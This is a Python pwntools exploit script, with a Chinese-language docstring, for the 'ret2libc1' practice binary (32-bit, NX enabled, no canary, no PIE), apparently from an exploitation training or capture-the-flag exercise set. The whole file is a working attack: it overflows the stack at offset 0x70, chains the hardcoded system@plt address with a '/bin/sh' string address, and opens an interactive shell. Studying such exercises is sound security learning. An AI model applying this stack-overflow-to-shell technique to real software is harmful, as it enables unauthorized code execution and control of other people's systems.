#!/usr/bin/env python3
"""ret2libc1：程序里有 system@plt 与 "/bin/sh"，直接拼出 system 的栈帧。

目标
    ret/ret2libc1（i386，NX on / no canary / no PIE）

要素
    system@plt = 0x08048460
    "/bin/sh"  = 0x08048720（.rodata）

利用思路
    IA-32 走 cdecl：参数位于返回地址之上。覆盖返回地址为 system@plt 后，
    栈需摆成 [system@plt][占位返回地址]["/bin/sh" 地址]。
    system 不区分自己是被 call 还是被 ret 进入，只按 cdecl 读取 [esp+4]。
    栈偏移：0x6c + 4 = 0x70。

运行：python src/exp_rop/ret2libc1.py
"""

from pathlib import Path

from pwn import context, flat, process

ROOT = Path(__file__).resolve().parents[2]
BIN = ROOT / "ret" / "ret2libc1"

OFFSET = 0x70

SYSTEM_PLT = 0x08048460
BINSH = 0x08048720
RET_PLACEHOLDER = 0xDEADBEEF   # system 返回后的去处，拿到 shell 后不再关心

context.arch = "i386"
context.log_level = "info"


def payload() -> bytes:
    return flat(
        b"A" * OFFSET,
        SYSTEM_PLT,
        RET_PLACEHOLDER,
        BINSH,
    )


def main() -> None:
    p = process(str(BIN))
    p.recvuntil(b"RET2LIBC >_<\n")
    p.sendline(payload())
    p.interactive()


if __name__ == "__main__":
    main()
